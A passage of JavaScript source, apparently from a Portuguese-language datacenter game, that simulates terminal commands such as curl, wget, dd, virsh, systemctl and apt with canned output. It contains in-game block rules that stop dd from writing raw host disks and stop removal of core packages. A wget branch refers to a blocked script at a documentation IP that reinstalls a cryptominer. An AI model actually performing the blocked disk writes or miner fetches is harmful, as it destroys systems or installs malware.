      return { code: 0, host, body: ['<html><body><h1>It works!</h1></body></html>'], type: 'text/html' };
    }
    return { code: 0, host, type: 'text/html; charset=UTF-8', body: ['<!doctype html>', '<html>', '<head>', '    <title>' + host + '</title>', '    <meta charset="utf-8" />', '</head>', '<body>', '<div>', '    <h1>' + host + '</h1>', '</div>', '</body>', '</html>'] };
  }
  CMD.curl = (c) => {
    const { f, pos } = getopt(c.args, 'oXHdwmuA', ['output', 'request', 'header', 'data', 'max-time', 'user-agent', 'write-out']);
    const url = pos[0];
    if (!url) { c.err('curl: try \'curl --help\' or \'curl --manual\' for more information'); c.code = 2; return; }
    const r = httpGet(c, url);
    if (r.code === 6) { c.err('curl: (6) Could not resolve host: ' + r.host); c.code = 6; return; }
    if (r.code === 7) { c.err('curl: (7) Failed to connect to ' + r.host + ' port 80 after 3 ms: Couldn\'t connect to server'); c.code = 7; return; }
    if (!r.body) { c.err('curl: (7) Failed to connect to ' + r.host + ' port 80 after 1 ms: Couldn\'t connect to server'); c.code = 7; return; }
    const k = c.env.now();
    const hdr = ['HTTP/' + (/^https/.test(url) ? '2' : '1.1') + ' 200 ' + (/^https/.test(url) ? '' : 'OK'), 'date: ' + k.dow + ', ' + z2(k.D) + ' ' + k.mon + ' ' + k.Y + ' ' + z2((k.hh + 3) % 24) + ':' + z2(k.mm) + ':' + z2(k.ss) + ' GMT', 'content-type: ' + r.type, 'content-length: ' + r.body.join('\n').length, ''];
    if (f.I || f.head) { c.lines(hdr); return; }
    const out = f.o || f.output;
    if (f.O || out) { const name = out || url.split('/').pop() || 'index.html'; const w = c.fs.write(c.abs(name), r.body); if (w.err) { c.err('curl: (23) Failed writing body'); return; } if (!f.s && !f.silent) c.lines(['  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current', '                                 Dload  Upload   Total   Spent    Left  Speed', '100  ' + lpad(r.body.join('\n').length, 5) + '  100  ' + lpad(r.body.join('\n').length, 5) + '    0     0  41231      0 --:--:-- --:--:-- --:--:-- 41282']); return; }
    if (f.i || f.include) c.lines(hdr);
    c.lines(r.body);
  };
  CMD.wget = (c) => {
    const { f, pos } = getopt(c.args, 'Oq', ['output-document']);
    const url = pos[0];
    if (!url) { c.err('wget: missing URL'); c.code = 1; return; }
    const r = httpGet(c, url);
    const k = c.env.now();
    const ts = '--' + k.Y + '-' + z2(k.M) + '-' + z2(k.D) + ' ' + z2(k.hh) + ':' + z2(k.mm) + ':' + z2(k.ss) + '--  ' + url;
    if (r.code === 6) { if (!f.q) { c.err(ts); c.err('Resolving ' + r.host + ' (' + r.host + ')... failed: Temporary failure in name resolution.'); c.err("wget: unable to resolve host address '" + r.host + "'"); } c.code = 4; return; }
    if (!r.body) { if (!f.q) c.err('failed: Connection refused.'); c.code = 4; return; }
    const out = f.O != null ? f.O : f['output-document'] != null ? f['output-document'] : url.split('/').pop() || 'index.html';
    if (out === '-') { if (/198\.51\.100\.77/.test(url)) c.note('(é o script que reinstala o minerador; o NOC bloqueou a execução)'); c.lines(r.body); return; }
    const w = c.fs.write(c.abs(out), r.body);
    if (!f.q) c.err([ts, 'Resolving ' + r.host + ' (' + r.host + ')... 142.250.' + hash(r.host) % 200 + '.' + hash(r.host + 'x') % 250, 'Connecting to ' + r.host + '|:443... connected.', 'HTTP request sent, awaiting response... 200 OK', 'Length: ' + r.body.join('\n').length + ' [' + r.type.split(';')[0] + ']', "Saving to: '" + out + "'", '', out + '            100%[===================>]   ' + r.body.join('\n').length + '  --.-KB/s    in 0s', '', z2(k.hh) + ':' + z2(k.mm) + ':' + z2(k.ss) + " (41.2 MB/s) - '" + out + "' saved [" + r.body.join('\n').length + '/' + r.body.join('\n').length + ']', ''].join('\n'));
    c.code = w.err ? 3 : 0;
    // wget escreve o progresso em stderr; não é erro
    if (!w.err) c.code = 0;
  };
  CMD.scp = CMD.rsync = (c) => { c.err('ssh: connect to host ' + ((c.args.find((a) => a.includes(':')) || ':').split(':')[0] || '?') + ' port 22: Connection refused'); c.note('(cópia entre hosts não é simulada; a migração de VMs usa virsh migrate)'); };
  CMD.tar = CMD.gzip = CMD.gunzip = CMD.zip = CMD.unzip = (c) => { c.note('(' + c.argv[0] + ': compactação não é simulada no terminal do jogo)'); };
  CMD.dd = (c) => { if (c.args.some((a) => /^of=\/dev\/(sd|nvme|dm)/.test(a))) { c.err('dd: failed to open \'' + c.args.find((a) => a.startsWith('of=')).slice(3) + '\': Operation not permitted'); c.note('(bloqueado pelo NOC: escrita direta no disco do host)'); return; } c.lines(['0+0 records in', '0+0 records out', '0 bytes copied, 2.1e-05 s, 0.0 kB/s']); };
  CMD.yes = (c) => { for (let i = 0; i < 20; i++) c.out(c.args.join(' ') || 'y'); };
  CMD.diff = (c) => {
    const ins = inputs(c, c.args.filter((a) => !a.startsWith('-')).slice(0, 2), 'diff');
    if (ins.length < 2) return;
    const [a, b] = ins.map((i) => i.lines);
    if (a.join('\n') === b.join('\n')) return;
    c.code = 1;
    const n = Math.max(a.length, b.length);
    for (let i = 0; i < n; i++) if (a[i] !== b[i]) { c.out((i + 1) + 'c' + (i + 1)); if (a[i] != null) c.out('< ' + a[i]); c.out('---'); if (b[i] != null) c.out('> ' + b[i]); }
  };
  CMD['qemu-img'] = (c) => {
    if (c.args[0] !== 'info') { c.err("qemu-img: Command '" + (c.args[0] || '') + "' not supported pelo simulador (use qemu-img info <arquivo>)"); return; }
    const p = c.args.slice(1).find((a) => !a.startsWith('-'));
    const n = p && c.fs.stat(c.abs(p));
    if (!n) { c.err("qemu-img: Could not open '" + (p || '') + "': Could not open '" + (p || '') + "': No such file or directory"); return; }
    const sz = c.fs.size(n);
    c.lines(['image: ' + p, 'file format: qcow2', 'virtual size: ' + human(sz / 0.62 / 1073741824) + 'iB (' + Math.round(sz / 0.62) + ' bytes)', 'disk size: ' + human(sz / 1073741824) + 'iB', 'cluster_size: 65536', 'Format specific information:', '    compat: 1.1', '    compression type: zlib', '    lazy refcounts: false', '    refcount bits: 16', '    corrupt: false', '    extended l2: false', 'Child node \'/file\':', '    filename: ' + p, '    protocol type: file', '    file length: ' + human(sz / 1073741824) + 'iB (' + sz + ' bytes)', '    disk size: ' + human(sz / 1073741824) + 'iB']);
  };

  // virsh: comandos extras (o resto vai para linux.js)
  const virshBase = (c) => { const r = viaRun1(c.env, c.argv, c.stdin, { out: [], err: [], notes: [], code: 0 }); c.lines(r.out); r.err.forEach((e) => c.err(e)); r.notes.forEach((x) => c.note(x.t)); c.code = r.code; };
  CMD.virsh = (c) => {
    const { state, dev } = c.env;
    const sub = c.args[0];
    const list = vms().ofHost(state, dev.id);
    const find = (q) => list.find((x) => vms().name(state, x) === q || x.id === q);
    const arg = c.args.slice(1).find((a) => !a.startsWith('-'));
    if (sub === 'list' && (c.args.includes('--name') || c.args.includes('--uuid'))) { for (const x of list) if (c.args.includes('--all') || vms().state(state, x) === 'running') c.out(c.args.includes('--uuid') ? LX().uuid('vm' + x.id) : vms().name(state, x)); return; }
    if (sub === 'dumpxml' || sub === 'domblklist' || sub === 'domiflist' || sub === 'domuuid' || sub === 'vcpucount' || sub === 'dommemstat') {
      if (!arg) return c.err('error: command \'' + sub + '\' requires <domain> option');
      const x = find(arg);
      if (!x) { c.err("error: failed to get domain '" + arg + "'"); return; }
      const name = vms().name(state, x);
      if (sub === 'dumpxml') return c.lines(LF().domainXml(c.env, x).slice(7));
      if (sub === 'domuuid') return c.out(LX().uuid('vm' + x.id));
      if (sub === 'domblklist') return c.lines([' Target   Source', '------------------------------------------------', ' vda      /var/lib/libvirt/images/' + name + '.qcow2', '']);
      if (sub === 'domiflist') return c.lines([' Interface   Type     Source   Model    MAC', '-------------------------------------------------------------', ' vnet' + list.indexOf(x) + '       bridge   br0      virtio   ' + T.mac('nic' + x.id, 'QEMU'), '']);
      if (sub === 'vcpucount') return c.lines(['maximum      config         ' + x.req.vcpu, 'maximum      live           ' + x.req.vcpu, 'current      config         ' + x.req.vcpu, 'current      live           ' + x.req.vcpu]);
      if (sub === 'dommemstat') return c.lines(['actual ' + x.req.ramGB * 1048576, 'swap_in 0', 'swap_out 0', 'major_fault 2817', 'minor_fault 1847722', 'unused ' + Math.round(x.req.ramGB * 1048576 * 0.31), 'available ' + Math.round(x.req.ramGB * 1048576 * 0.98), 'usable ' + Math.round(x.req.ramGB * 1048576 * 0.42), 'rss ' + Math.round(x.req.ramGB * 1048576 * 1.02)]);
    }
    if (sub === 'nodeinfo') { const sp = DCT.sim.hw.specs(dev); const cpu = HW.cpus[dev.config.cpu]; return c.lines(['CPU model:           x86_64', 'CPU(s):              ' + sp.vcpu, 'CPU frequency:       ' + Math.round(cpu.ghz * 1000) + ' MHz', 'CPU socket(s):       1', 'Core(s) per socket:  ' + cpu.cores, 'Thread(s) per core:  ' + cpu.threads / cpu.cores, 'NUMA cell(s):        ' + dev.config.cpuCount, 'Memory size:         ' + Math.round(sp.ramGB * 0.983 * 1048576) + ' KiB']); }
    if (sub === 'version') { const id = LF().distroId(dev); return c.lines(['Compiled against library: libvirt ' + (id === 'debian' ? '9.0.0' : '10.0.0'), 'Using library: libvirt ' + (id === 'debian' ? '9.0.0' : '10.0.0'), 'Using API: QEMU ' + (id === 'debian' ? '9.0.0' : '10.0.0'), 'Running hypervisor: QEMU ' + (id === 'rhel' ? '8.2.0' : id === 'debian' ? '7.2.11' : '8.2.2')]); }
    if (sub === 'net-list') return c.lines([' Name      State    Autostart   Persistent', '--------------------------------------------', ' default   active   yes         yes', '']);
    if (sub === 'pool-list') return c.lines([' Name      State    Autostart', '-------------------------------', ' default   active   yes', '']);
    if (sub === 'hostname') return c.out(T.hostName(dev));
    if (sub === 'edit') return c.note('(virsh edit abre um editor; o XML das VMs dos clientes é gerenciado pelo contrato. Veja com virsh dumpxml)');
    if (sub === 'undefine') { c.err('error: Failed to undefine domain \'' + (arg || '') + '\''); c.err('error: Requested operation is not valid: cannot undefine domain with existing contract'); c.note('(bloqueado pelo NOC: VM de cliente com contrato ativo)'); return; }
    return virshBase(c);
  };

  // systemctl: mais unidades e listagens (start/stop/status básicos vão para linux.js)
  CMD.systemctl = (c) => {
    const { f, pos } = getopt(c.args, 't', ['type', 'state']);
    const id = LF().distroId(c.env.dev);
    const svcs = LF().serviceList(id);
    const sub = pos[0];
    const norm = (u) => (u && !u.includes('.') ? u + '.service' : u);
    const find = (u) => svcs.find((s) => s.unit === norm(u) || (u === 'ssh' && s.unit === 'sshd.service') || (u === 'sshd' && s.unit === 'ssh.service') || (u === 'cron' && s.unit === 'crond.service') || (u === 'crond' && s.unit === 'cron.service'));
    if (!sub || sub === 'list-units') {
      const hl = '  UNIT                                     LOAD   ACTIVE SUB     DESCRIPTION';
      c.out(hl);
      for (const s of svcs) c.out('  ' + pad(s.unit, 40) + ' loaded active running ' + s.desc);
      c.lines(['', 'Legend: LOAD   → Reflects whether the unit definition was properly loaded.', '        ACTIVE → The high-level unit activation state, i.e. generalization of SUB.', '        SUB    → The low-level unit activation state, values depend on unit type.', '', svcs.length + ' loaded units listed. Pass --all to see loaded but inactive units, too.', 'To show all installed unit files use \'systemctl list-unit-files\'.']);
      return;
    }
    if (sub === 'list-unit-files') { c.out('UNIT FILE                                  STATE           PRESET'); for (const s of svcs) c.out(pad(s.unit, 42) + ' enabled         enabled'); c.out(''); c.out(svcs.length + ' unit files listed.'); return; }
    if (sub === '--failed' || f.failed || sub === 'list-jobs') { c.out('  UNIT LOAD ACTIVE SUB DESCRIPTION'); c.out(''); c.out('0 loaded units listed.'); return; }
    if (sub === 'daemon-reload' || sub === 'enable' || sub === 'disable' || sub === 'mask' || sub === 'unmask') {
      if ((sub === 'enable' || sub === 'disable') && pos[1] && !find(pos[1])) { c.err('Failed to ' + sub + ' unit: Unit file ' + norm(pos[1]) + ' does not exist.'); return; }
      if (sub === 'disable' && pos[1]) c.out('Removed "/etc/systemd/system/multi-user.target.wants/' + norm(pos[1]) + '".');
      return;
    }
    if (sub === 'is-enabled') { const s = find(pos[1]); if (!s) { c.out('not-found'); c.code = 1; } else c.out('enabled'); return; }
    if (sub === 'is-active') { const s = find(pos[1]); if (!s) { c.out('inactive'); c.code = 3; } else c.out('active'); return; }
    if (sub === 'status' && pos[1]) {
      const s = find(pos[1]);
      if (!s) { c.err('Unit ' + norm(pos[1]) + ' could not be found.'); c.code = 4; return; }
      const { state, dev } = c.env;
      const p = LF().procs(c.env).find((x) => s.exec.split(' ')[0].endsWith('/' + x.comm) || x.cmd.startsWith(s.exec.split(' ')[0]) || (s.unit.startsWith('ssh') && x.pid === 1104) || (s.unit === 'libvirtd.service' && x.pid === 1873));
      const since = T.clock(dev.bootAt != null ? dev.bootAt : state.time.hour, 40 + hash(s.unit) % 20);
      const ago = Math.max(0, state.time.hour - (dev.bootAt || 0));
      const agoTxt = ago >= 24 ? Math.floor(ago / 24) + ' day' + (ago >= 48 ? 's' : '') + ' ' + (ago % 24) + 'h ago' : ago + 'h ' + c.env.now().mm + 'min ago';
      const lines = ['● ' + s.unit + ' - ' + s.desc, '     Loaded: loaded (/usr/lib/systemd/system/' + s.unit + '; enabled; preset: enabled)', '     Active: active (running) since ' + since.dow + ' ' + since.Y + '-' + z2(since.M) + '-' + z2(since.D) + ' ' + z2(since.hh) + ':' + z2(since.mm) + ':' + z2(since.ss) + ' -03; ' + agoTxt];
      if (s.unit.startsWith('ssh')) lines.push('TriggeredBy: ● ssh.socket'.replace(/TriggeredBy.*/, id === 'ubuntu' ? 'TriggeredBy: ● ssh.socket' : '').trim() || null);
      lines.push('       Docs: man:' + s.unit.replace(/\.service$/, '').replace(/@.*/, '') + '(8)');
      if (p) lines.push('   Main PID: ' + p.pid + ' (' + p.comm + ')', '      Tasks: ' + (s.unit === 'libvirtd.service' ? 21 : 1 + hash(s.unit) % 6) + ' (limit: 1231502)', '     Memory: ' + (p.rss / 1024).toFixed(1) + 'M (peak: ' + (p.rss / 900).toFixed(1) + 'M)', '        CPU: ' + Math.max(1, Math.round(p.time)) + 's', '     CGroup: /system.slice/' + s.unit, '             └─' + p.pid + ' ' + p.cmd.slice(0, 90));
      c.lines(lines.filter(Boolean));
      const jl = LX().journalLines(state, dev, { unit: s.unit === 'libvirtd.service' ? 'libvirtd' : s.unit.startsWith('ssh') ? 'sshd' : s.unit.replace(/\.service$/, '') }).filter((l) => !(typeof l === 'object' && l.c === 'dim')).slice(-5);
      if (jl.length) { c.out(''); c.lines(jl); }
      return;
    }
    if (['start', 'stop', 'restart', 'reload', 'try-restart', 'reload-or-restart'].includes(sub)) {
      const u = pos[1];
      if (!u) { c.err('Too few arguments.'); return; }
      const s = find(u);
      if (!s) { c.err('Failed to ' + sub + ' ' + norm(u) + ': Unit ' + norm(u) + ' not found.'); c.code = 5; return; }
      if (sub === 'stop' && /^(ssh|sshd|libvirtd)\.service$/.test(s.unit)) { c.note('(bloqueado pelo NOC: parar ' + s.unit + ' derrubaria sua sessão ou as VMs dos clientes)'); c.code = 1; return; }
      return;
    }
    if (sub === 'reboot' || sub === 'poweroff' || sub === 'halt') return virshBaseLike(c, [sub]);
    return virshBaseLike(c, c.argv);
  };
  function virshBaseLike(c, argv) { const r = viaRun1(c.env, argv, c.stdin, { out: [], err: [], notes: [], code: 0 }); c.lines(r.out); r.err.forEach((e) => c.err(e)); r.notes.forEach((x) => c.note(x.t)); c.code = r.code; }

  // pacotes
  function needNet(c, repoHost) {
    if (c.env.snap.net.internetUp) return true;
    const id = LF().distroId(c.env.dev);
    if (id === 'rhel') { c.lines(['Updating Subscription Management repositories.']); c.err('Errors during downloading metadata for repository \'rhel-9-for-x86_64-baseos-rpms\':'); c.err('  - Curl error (6): Couldn\'t resolve host name for https://cdn.redhat.com/content/dist/rhel9/9/x86_64/baseos/os/repodata/repomd.xml [Could not resolve host: cdn.redhat.com]'); c.err('Error: Failed to download metadata for repo \'rhel-9-for-x86_64-baseos-rpms\': Cannot download repomd.xml: Cannot download repodata/repomd.xml: All mirrors were tried'); return false; }
    c.out('Ign:1 ' + repoHost + ' InRelease');
    c.out('Err:1 ' + repoHost + ' InRelease');
    c.out("  Temporary failure resolving '" + repoHost.split('/')[2] + "'");
    c.out('Reading package lists... Done');
    c.err('W: Failed to fetch ' + repoHost + '/dists/' + (id === 'debian' ? 'bookworm' : 'noble') + '/InRelease  Temporary failure resolving \'' + repoHost.split('/')[2] + '\'');
    c.err('W: Some index files failed to download. They have been ignored, or old ones used instead.');
    return false;
  }
  CMD.apt = CMD['apt-get'] = (c) => {
    const { f, pos } = getopt(c.args, 'o');
    const sub = pos[0];
    const dev = c.env.dev;
    const id = LF().distroId(dev);
    const repo = id === 'debian' ? 'http://deb.debian.org/debian' : 'http://br.archive.ubuntu.com/ubuntu';
    if (sub === 'update' || sub === 'upgrade' || sub === 'full-upgrade' || sub === 'dist-upgrade') { if (!needNet(c, repo)) { c.code = 100; return; } return virshBaseLike(c, c.argv); }
    if (sub === 'list' && (f.installed || c.args.includes('--installed'))) {
      c.out('Listing... Done');
      const base = [['adduser', '3.137ubuntu1', 'all'], ['bash', '5.2.21-2ubuntu4', 'amd64'], ['coreutils', '9.4-3ubuntu6', 'amd64'], ['curl', '8.5.0-2ubuntu10.4', 'amd64'], ['libvirt-daemon-system', '10.0.0-2ubuntu8.4', 'amd64'], ['linux-image-generic', '6.8.0-45.45', 'amd64'], ['openssh-server', '1:9.6p1-3ubuntu13.5', 'amd64'], ['qemu-system-x86', '1:8.2.2+ds-0ubuntu1.4', 'amd64'], ['systemd', '255.4-1ubuntu8.4', 'amd64']];
      const extra = Object.keys(PKG).filter((k) => installed(dev, k)).map((k) => [pkgName(k, id), PKG[k].v[id], 'amd64']);
      for (const p of base.concat(extra).sort()) c.out(p[0] + '/' + (id === 'debian' ? 'stable' : 'noble-updates') + ',now ' + p[1] + ' ' + p[2] + ' [installed]');
      return;
    }
    if (sub === 'install' || sub === 'reinstall') {
      const names = pos.slice(1);
      if (!names.length) { c.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done', '0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.']); return; }
      if (f['only-upgrade'] || c.args.includes('--only-upgrade') || names.some((n) => ['openssh-server', 'linux-image-generic', 'libvirt-daemon-system'].includes(n))) return virshBaseLike(c, c.argv);
      const keys = [];
      for (const n of names) {
        const k = pkgByName(n, id);
        if (!k || (PKG[k].only && !PKG[k].only.includes(id))) { c.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done']); c.err('E: Unable to locate package ' + n); c.code = 100; return; }
        keys.push(k);
      }
      if (!needNet(c, repo)) { c.code = 100; return; }
      c.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done']);
      const fresh = keys.filter((k) => !installed(dev, k));
      for (const k of keys.filter((x) => installed(dev, x))) c.out(pkgName(k, id) + ' is already the newest version (' + PKG[k].v[id] + ').');
      if (!fresh.length) { c.out('0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.'); return; }
      const kb = fresh.reduce((a, k) => a + PKG[k].kb, 0);
      c.lines(['The following NEW packages will be installed:', '  ' + fresh.map((k) => pkgName(k, id)).join(' '), '0 upgraded, ' + fresh.length + ' newly installed, 0 to remove and 0 not upgraded.', 'Need to get ' + (kb >= 1000 ? (kb / 1000).toFixed(1) + ' MB' : kb + ' kB') + ' of archives.', 'After this operation, ' + Math.round(kb * 2.6) + ' kB of additional disk space will be used.']);
      fresh.forEach((k, i) => c.out('Get:' + (i + 1) + ' ' + repo + ' ' + (id === 'debian' ? 'bookworm/main' : 'noble/' + PKG[k].repo) + ' amd64 ' + pkgName(k, id) + ' amd64 ' + PKG[k].v[id] + ' [' + PKG[k].kb + ' kB]'));
      c.out('Fetched ' + kb + ' kB in 0s (' + (kb * 7) + ' kB/s)');
      for (const k of fresh) c.lines(['Selecting previously unselected package ' + pkgName(k, id) + '.', '(Reading database ... ' + (112847 + hash(dev.id) % 900) + ' files and directories currently installed.)', 'Preparing to unpack .../' + pkgName(k, id) + '_' + PKG[k].v[id].replace(/^\d+:/, '') + '_amd64.deb ...', 'Unpacking ' + pkgName(k, id) + ' (' + PKG[k].v[id] + ') ...']);
      for (const k of fresh) c.out('Setting up ' + pkgName(k, id) + ' (' + PKG[k].v[id] + ') ...');
      c.out('Processing triggers for man-db (' + (id === 'debian' ? '2.11.2-2' : '2.12.0-4build2') + ') ...');
      dev.pkgs = (dev.pkgs || []).concat(fresh.filter((k) => !(PKG[k].pre || []).includes(id)));
      return;
    }
    if (sub === 'remove' || sub === 'purge' || sub === 'autoremove') {
      const names = pos.slice(1);
      if (sub === 'autoremove') { c.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done', '0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.']); return; }
      const core = names.find((n) => /openssh-server|libvirt|qemu|linux-image|systemd|bash|coreutils|apt/.test(n));
      if (core) { c.note('(bloqueado pelo NOC: remover ' + core + ' quebraria o host)'); c.code = 1; return; }
      const keys = names.map((n) => pkgByName(n, id)).filter((k) => k && installed(dev, k));
      c.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done']);
      if (!keys.length) { for (const n of names) c.out('Package \'' + n + '\' is not installed, so not removed'); c.out('0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.'); return; }
      const doIt = (e) => { dev.pkgs = (dev.pkgs || []).filter((k) => !keys.includes(k)); if (keys.some((k) => (PKG[k].pre || []).includes(id))) dev.pkgsRemoved = (dev.pkgsRemoved || []).concat(keys); e.out('(Reading database ... 112847 files and directories currently installed.)'); for (const k of keys) e.out('Removing ' + pkgName(k, id) + ' (' + PKG[k].v[id] + ') ...'); e.out('Processing triggers for man-db (2.12.0-4build2) ...'); };
      c.lines(['The following packages will be REMOVED:', '  ' + keys.map((k) => pkgName(k, id)).join(' '), '0 upgraded, 0 newly installed, ' + keys.length + ' to remove and 0 not upgraded.', 'After this operation, ' + keys.reduce((a, k) => a + PKG[k].kb * 2.6, 0).toFixed(0) + ' kB disk space will be freed.']);
      if (f.y || f.yes) { doIt({ out: (t) => c.out(t) }); return; }
      c.out('Do you want to continue? [Y/n] ');
      c.env.ctx.pending = (e2, ans) => { if (/^n/i.test(ans.trim())) { e2.out('Abort.'); return; } doIt(e2); };
      return;
    }
    if (sub === 'show' || sub === 'policy' || sub === 'search' || sub === 'info') {
      const n = pos[1];
      if (sub === 'search') { const hits = Object.keys(PKG).filter((k) => (!PKG[k].only || PKG[k].only.includes(id)) && pkgName(k, id).includes(n || '')); c.out('Sorting... Done'); c.out('Full Text Search... Done'); for (const k of hits) { c.out(pkgName(k, id) + '/' + (id === 'debian' ? 'stable' : 'noble') + ' ' + PKG[k].v[id] + ' amd64' + (installed(dev, k) ? ' [installed]' : '')); c.out('  ' + (PKG[k].bins.join(', '))); c.out(''); } return; }
      const k = pkgByName(n || '', id);
      if (!k) { if (sub === 'policy') return; c.err('N: Unable to locate package ' + n); c.err('E: No packages found'); c.code = 100; return; }
      if (sub === 'policy') return c.lines([pkgName(k, id) + ':', '  Installed: ' + (installed(dev, k) ? PKG[k].v[id] : '(none)'), '  Candidate: ' + PKG[k].v[id], '  Version table:', '     ' + PKG[k].v[id] + ' 500', '        500 ' + repo + ' ' + (id === 'debian' ? 'bookworm/main' : 'noble/' + PKG[k].repo) + ' amd64 Packages']);
      return c.lines(['Package: ' + pkgName(k, id), 'Version: ' + PKG[k].v[id], 'Priority: optional', 'Section: utils', 'Installed-Size: ' + Math.round(PKG[k].kb * 2.6) + ' kB', 'Download-Size: ' + PKG[k].kb + ' kB', 'APT-Manual-Installed: ' + (installed(dev, k) ? 'yes' : 'no'), 'APT-Sources: ' + repo + ' ' + (id === 'debian' ? 'bookworm/main' : 'noble/' + PKG[k].repo) + ' amd64 Packages', 'Description: provides ' + PKG[k].bins.join(', '), '']);
    }
    if (sub === 'clean' || sub === 'autoclean') return;
    return virshBaseLike(c, c.argv);
  };
  CMD['apt-cache'] = (c) => CMD.apt(Object.assign(c, { args: c.args[0] === 'policy' || c.args[0] === 'show' || c.args[0] === 'search' ? c.args : ['show'].concat(c.args) }));
  CMD.dpkg = CMD['dpkg-query'] = (c) => {
    const id = LF().distroId(c.env.dev);
    const SEC = DCT.sim.security;
    const vuln = (pkg) => SEC.ensure(c.env.state).advisories.some((a) => DCT.data.security.advisories[a.kind].pkg === pkg && SEC.hostStatus(c.env.state, a, c.env.dev.id) === 'vulnerable');
    const ver = (pkg, base, fixed) => (vuln(pkg) ? base : fixed);
    const list = [['adduser', '3.137ubuntu1', 'all', 'add and remove users and groups'], ['bash', '5.2.21-2ubuntu4', 'amd64', 'GNU Bourne Again SHell'], ['coreutils', '9.4-3ubuntu6', 'amd64', 'GNU core utilities'], ['libvirt-daemon-system', ver('libvirt-daemon-system', '10.0.0-2ubuntu8.3', '10.0.0-2ubuntu8.5'), 'amd64', 'Libvirt daemon configuration files'], ['linux-image-' + LX().cur().kernel, LX().cur().kernel.replace(/-generic$/, '') + '.45', 'amd64', 'Signed kernel image generic'], ['openssh-server', ver('openssh-server', '1:9.6p1-3ubuntu13.4', '1:9.6p1-3ubuntu13.5'), 'amd64', 'secure shell (SSH) server, for secure access from remote machines'], ['qemu-system-x86', '1:8.2.2+ds-0ubuntu1.4', 'amd64', 'QEMU full system emulation binaries (x86)'], ['systemd', '255.4-1ubuntu8.4', 'amd64', 'system and service manager']]
      .concat(Object.keys(PKG).filter((k) => installed(c.env.dev, k)).map((k) => [pkgName(k, id), PKG[k].v[id], 'amd64', 'provides ' + PKG[k].bins.join(', ')]));
    if (c.args[0] === '-l' || c.args[0] === '--list') {
      const pat = c.args[1] ? c.fs.globRe(c.args[1]) : null;
      c.lines(['Desired=Unknown/Install/Remove/Purge/Hold', '| Status=Not/Inst/Conf-files/Unpacked/halF-conf/Half-inst/trig-aWait/Trig-pend', '|/ Err?=(none)/Reinst-required (Status,Err: uppercase=bad)', '||/ Name                            Version                      Architecture Description', '+++-===============================-============================-============-=================================================================']);
      for (const p of list.sort()) if (!pat || pat.test(p[0])) c.out('ii  ' + pad(p[0], 31) + ' ' + pad(p[1], 28) + ' ' + pad(p[2], 12) + ' ' + p[3]);
      return;
    }
    if (c.args[0] === '-s' || c.args[0] === '--status') { const p = list.find((x) => x[0] === c.args[1]); if (!p) { c.err("dpkg-query: package '" + c.args[1] + "' is not installed and no information is available"); return; } return c.lines(['Package: ' + p[0], 'Status: install ok installed', 'Architecture: ' + p[2], 'Version: ' + p[1], 'Description: ' + p[3]]); }
    if (c.args[0] === '-L') { const k = pkgByName(c.args[1] || '', id); if (!k || !installed(c.env.dev, k)) { c.err("dpkg-query: package '" + c.args[1] + "' is not installed"); return; } return c.lines(['/.', '/usr', '/usr/bin'].concat(PKG[k].bins.map((b) => '/usr/bin/' + b), ['/usr/share/doc/' + pkgName(k, id)])); }
    c.err('dpkg: error: need an action option');
  };
  CMD.dnf = CMD.yum = (c) => {
    const { f, pos } = getopt(c.args, '');
    const sub = pos[0];
    const dev = c.env.dev;
    const id = 'rhel';
    const head = ['Updating Subscription Management repositories.', 'Last metadata expiration check: 0:41:12 ago on ' + T.linuxDate(c.env.now()) + '.'];
    if (['check-update', 'upgrade', 'update', 'updateinfo', 'makecache'].includes(sub) || (sub === 'list' && !f.installed && pos[1] !== 'installed')) { if (!needNet(c)) { c.code = 1; return; } return virshBaseLike(c, c.argv); }
    if (sub === 'repolist') return c.lines(['Updating Subscription Management repositories.', 'repo id                                         repo name', 'rhel-9-for-x86_64-appstream-rpms                Red Hat Enterprise Linux 9 for x86_64 - AppStream (RPMs)', 'rhel-9-for-x86_64-baseos-rpms                   Red Hat Enterprise Linux 9 for x86_64 - BaseOS (RPMs)']);
    if (sub === 'list' && (f.installed || pos[1] === 'installed')) { c.lines(['Updating Subscription Management repositories.', 'Installed Packages']); for (const p of [['bash.x86_64', '5.1.8-9.el9', '@anaconda'], ['kernel.x86_64', LX().cur().kernel.replace('.x86_64', ''), '@anaconda'], ['libvirt-daemon.x86_64', '10.0.0-6.7.el9_4', '@rhel-9-for-x86_64-appstream-rpms'], ['openssh-server.x86_64', '8.7p1-38.el9_4.1', '@anaconda'], ['qemu-kvm.x86_64', '17:8.2.0-11.el9_4.6', '@rhel-9-for-x86_64-appstream-rpms'], ['systemd.x86_64', '252-32.el9_4.7', '@anaconda']].concat(Object.keys(PKG).filter((k) => installed(dev, k)).map((k) => [pkgName(k, id) + '.x86_64', PKG[k].v.rhel, '@rhel-9-for-x86_64-appstream-rpms']))) c.out(pad(p[0], 40) + pad(p[1], 30) + p[2]); return; }
    if (sub === 'install' || sub === 'remove' || sub === 'erase') {
      const names = pos.slice(1);
      if (!names.length) { c.err('Error: Need to pass a list of pkgs to ' + sub); c.code = 1; return; }
      if (sub === 'install') {
        const keys = [];
        for (const n of names) { const k = pkgByName(n, id); if (!k || (PKG[k].only && !PKG[k].only.includes(id))) { c.lines(head); c.err('No match for argument: ' + n); c.err('Error: Unable to find a match: ' + n); c.code = 1; return; } keys.push(k); }
        if (!needNet(c)) { c.code = 1; return; }
        c.lines(head);
        const fresh = keys.filter((k) => !installed(dev, k));
        for (const k of keys.filter((x) => installed(dev, x))) c.out('Package ' + pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64 is already installed.');
        if (!fresh.length) { c.lines(['Dependencies resolved.', 'Nothing to do.', 'Complete!']); return; }
        c.lines(['Dependencies resolved.', '================================================================================', ' Package         Architecture  Version                  Repository                      Size', '================================================================================', 'Installing:']);
        for (const k of fresh) c.out(' ' + pad(pkgName(k, id), 15) + ' x86_64        ' + pad(PKG[k].v.rhel, 24) + ' rhel-9-for-x86_64-appstream-rpms ' + Math.round(PKG[k].kb * 1.2) + ' k');
